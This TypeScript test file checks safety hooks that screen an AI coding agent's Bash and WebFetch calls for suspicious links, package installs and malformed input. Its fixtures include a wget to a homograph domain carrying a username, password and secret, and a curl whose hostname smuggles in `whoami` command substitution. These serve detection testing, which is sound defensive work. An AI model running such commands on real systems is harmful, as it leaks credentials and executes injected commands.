import type { HookInput } from "@anthropic-ai/claude-agent-sdk";
import { describe, expect, it } from "vite-plus/test";
import { withClaudeSafetyHook } from "./ClaudeSafetyHook.ts";
import { makeNoShellHooks } from "./ClaudeNoShellHook.ts";

const matcher = withClaudeSafetyHook(undefined).PreToolUse![0]!;
const call = (name: string, input: unknown) =>
  matcher.hooks[0]!(
    {
      hook_event_name: "PreToolUse",
      tool_name: name,
      tool_input: input,
      permission_mode: "bypassPermissions",
    } as HookInput,
    "id",
    { signal: new AbortController().signal },
  );

describe("Claude local checks", () => {
  it("keeps other hooks and leaves no-shell restrictions installed", () => {
    const original = { matcher: "Task", hooks: [] };
    const hooks = makeNoShellHooks("/scratch").install(
      withClaudeSafetyHook({ PreToolUse: [original] }),
    );
    expect(hooks.PreToolUse![0]).toBe(original);
    expect(hooks.PreToolUse![1]).toMatchObject({ matcher: "Bash|WebFetch", onFailure: "block" });
    expect(hooks.PreToolUse![2]!.matcher).toContain("Bash");
  });
  it("checks fetch in bypass mode without overriding permission decisions", async () => {
    const result = await call("WebFetch", { url: "https://example.org" });
    expect(result).toMatchObject({
      systemMessage: expect.stringContaining("No threat list"),
      hookSpecificOutput: { hookEventName: "PreToolUse" },
    });
    expect(JSON.stringify(result)).not.toContain("permissionDecision");
  });
  it("checks multiple shell links without disclosing command data", async () => {
    const result = JSON.stringify(
      await call("Bash", {
        command:
          "curl 'https://example.org/private' && wget http://reader:password@аpple.example/?secret",
      }),
    );
    expect(result).toMatch(/Requested link.*mixes scripts.*HTTPS/);
    expect(result).not.toMatch(/private|reader|password|secret/);
  });
  it.each([
    "npm i foo",
    'bash -c "npm install foo"',
    "/usr/local/bin/npm install foo",
    "pnpm --filter @app/web add lodash",
    "npm --prefix /app install",
    "uv tool install ruff",
    "pnpm add foo",
    "pip3 install foo",
    "uv pip install foo",
    "brew install foo",
  ])("reports %s", async (command) => {
    expect(await call("Bash", { command })).toMatchObject({
      systemMessage: expect.stringContaining("Package install detected"),
    });
  });
  it("stays quiet on routine commands and denies malformed input", async () => {
    expect(await call("Bash", { command: "git status" })).toEqual({});
    expect(await call("WebFetch", {})).toMatchObject({
      hookSpecificOutput: { permissionDecision: "deny" },
    });
    expect(await call("Bash", { command: "curl https://a`whoami`.example.org/x" })).toMatchObject({
      systemMessage: expect.stringContaining("dynamic"),
    });
    expect(await call("Bash", { command: "curl https://$HOST/path" })).toMatchObject({
      systemMessage: expect.stringContaining("dynamic"),
    });
  });
});
